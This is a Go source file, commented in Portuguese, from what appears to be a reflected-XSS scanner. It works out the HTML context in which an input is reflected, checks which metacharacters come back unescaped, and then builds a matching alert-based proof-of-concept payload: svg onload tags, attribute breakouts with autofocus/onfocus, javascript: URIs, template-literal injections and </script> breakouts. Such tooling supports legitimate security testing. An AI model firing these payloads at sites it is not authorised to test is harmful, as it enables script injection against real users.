package main

import (
	"strings"
)

const metacaracteres = `'"<>/ `

type contexto struct {
	Tipo string

	Aspas byte

	Tag   string
	Attr  string
	Trech string
}

func classificar(corpo string, pos int) contexto {
	antes := corpo[:pos]

	if i := ultimoIndiceCaseIns(antes, "<script"); i >= 0 {
		if j := ultimoIndiceCaseIns(antes, "</script"); j < i {
			c := contexto{Tipo: "script", Trech: recorte(corpo, pos)}
			c.Aspas = aspasAbertaEm(antes[i:])
			return c
		}
	}
	if i := strings.LastIndex(antes, "<!--"); i >= 0 {
		if j := strings.LastIndex(antes, "-->"); j < i {
			return contexto{Tipo: "comentario", Trech: recorte(corpo, pos)}
		}
	}
	if i := strings.LastIndexByte(antes, '<'); i >= 0 {
		if j := strings.LastIndexByte(antes, '>'); j < i {
			dentro := antes[i:]
			c := contexto{Tipo: "atributo", Trech: recorte(corpo, pos)}
			c.Tag = nomeDaTag(dentro)
			c.Aspas = aspasAbertaEm(dentro)
			c.Attr = nomeDoAtributo(dentro)
			if ehAtributoDeURI(c.Attr) && valorComecaAqui(dentro) {
				c.Tipo = "uri"
			}
			return c
		}
	}
	return contexto{Tipo: "html", Trech: recorte(corpo, pos)}
}

func sobreviventes(corpo string, pos int, ini, fim string) (string, bool) {
	depois := pos + len(ini)
	if depois > len(corpo) {
		return "", false
	}
	j := strings.Index(corpo[depois:], fim)
	if j < 0 || j > 120 {
		return "", false
	}
	regiao := corpo[depois : depois+j]
	var vivos []byte
	for i := 0; i < len(metacaracteres); i++ {
		if strings.IndexByte(regiao, metacaracteres[i]) >= 0 {
			vivos = append(vivos, metacaracteres[i])
		}
	}
	return string(vivos), true
}

func explorabilidade(c contexto, vivos, marcador string) (bool, string, string) {
	tem := func(b byte) bool { return strings.IndexByte(vivos, b) >= 0 }

	switch c.Tipo {
	case "html", "comentario":
		if tem('<') && tem('>') {
			return true, "o valor cai no corpo do HTML e `<` e `>` voltam literais — dá para abrir uma tag",
				"<svg onload=alert(" + marcador + ")>"
		}
		return false, "refletiu no corpo do HTML, mas `<`/`>` voltam escapados", ""

	case "atributo":
		switch c.Aspas {
		case '"', '\'':
			if tem(c.Aspas) {
				q := string(c.Aspas)
				handler, comoDispara := "onmouseover=alert("+marcador+")", "ao passar o mouse"
				if focavel(c.Tag) {
					handler, comoDispara = "autofocus onfocus=alert("+marcador+")", "SEM interação (autofocus)"
				}
				return true, "o valor está num atributo delimitado por " + q +
						" e essa aspas volta literal — dá para fechar o valor e acrescentar um handler que dispara " + comoDispara,
					q + " " + handler + " x=" + q
			}
			return false, "refletiu num atributo, mas a aspas que o delimita volta escapada", ""
		default:
			if tem('>') || tem(' ') {
				return true, "o valor está num atributo SEM aspas — um espaço já introduz outro atributo",
					" onmouseover=alert(" + marcador + ")"
			}
			return false, "refletiu num atributo sem aspas, mas nada que o separe voltou literal", ""
		}

	case "uri":
		return true, "o valor começa um atributo de URI (" + c.Attr + ") — um esquema javascript: executa sem metacaractere nenhum",
			"javascript:alert(" + marcador + ")"

	case "script":
		if c.Aspas == '`' {
			return true, "o valor está dentro de um template literal de JavaScript (backtick) — `${...}` executa sem quebrar a string",
				"${alert(" + marcador + ")}"
		}
		if c.Aspas != 0 {
			if tem(c.Aspas) {
				q := string(c.Aspas)
				return true, "o valor está dentro de uma string de JavaScript delimitada por " + q +
					", e essa aspas volta literal", q + "-alert(" + marcador + ")-" + q
			}
			if tem('<') && tem('/') && tem('>') {
				return true, "o valor está numa string de JavaScript e `</script>` volta literal — o bloco pode ser encerrado de dentro da string",
					"</script><svg onload=alert(" + marcador + ")>"
			}
			return false, "refletiu numa string de JavaScript, mas nem a aspas nem `</script>` voltam literais", ""
		}
		return true, "o valor cai como CÓDIGO dentro de um bloco <script>, fora de qualquer string",
			"alert(" + marcador + ")"
	}
	return false, "contexto não reconhecido", ""
}

func ultimoIndiceCaseIns(s, sub string) int {
	return strings.LastIndex(strings.ToLower(s), sub)
}

func aspasAbertaEm(s string) byte {
	var aberta byte
	for i := 0; i < len(s); i++ {
		c := s[i]
		if c != '"' && c != '\'' && c != '`' {
			continue
		}
		if aberta != 0 && i > 0 && s[i-1] == '\\' {
			continue
		}
		switch {
		case aberta == 0:
			aberta = c
		case aberta == c:
			aberta = 0
		}
	}
	return aberta
}

func nomeDaTag(dentro string) string {
	s := strings.TrimPrefix(dentro, "<")
	s = strings.TrimPrefix(s, "/")
	fim := strings.IndexAny(s, " \t\r\n>/")
	if fim < 0 {
		fim = len(s)
	}
	return strings.ToLower(s[:fim])
}

func nomeDoAtributo(dentro string) string {
	i := strings.LastIndexByte(dentro, '=')
	if i < 0 {
		return ""
	}
	j := i
	for j > 0 && (dentro[j-1] == ' ' || dentro[j-1] == '\t' || dentro[j-1] == '\n') {
		j--
	}
	k := j
	for k > 0 && ehNomeAttr(dentro[k-1]) {
		k--
	}
	return strings.ToLower(dentro[k:j])
}

func ehNomeAttr(c byte) bool {
	return c == '-' || c == '_' || c == ':' ||
		(c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9')
}

func ehAtributoDeURI(a string) bool {
	switch a {
	case "href", "src", "action", "formaction", "data", "poster", "xlink:href":
		return true
	}
	return false
}

func valorComecaAqui(dentro string) bool {
	i := strings.LastIndexByte(dentro, '=')
	if i < 0 {
		return false
	}
	resto := dentro[i+1:]
	resto = strings.TrimLeft(resto, " \t\r\n")
	resto = strings.TrimLeft(resto, "\"'")
	return resto == ""
}

func recorte(corpo string, pos int) string {
	ini := pos - 70
	if ini < 0 {
		ini = 0
	}
	fim := pos + 90
	if fim > len(corpo) {
		fim = len(corpo)
	}
	return strings.TrimSpace(strings.ReplaceAll(corpo[ini:fim], "\n", " "))
}

func focavel(tag string) bool {
	switch tag {
	case "input", "textarea", "select", "button":
		return true
	}
	return false
}
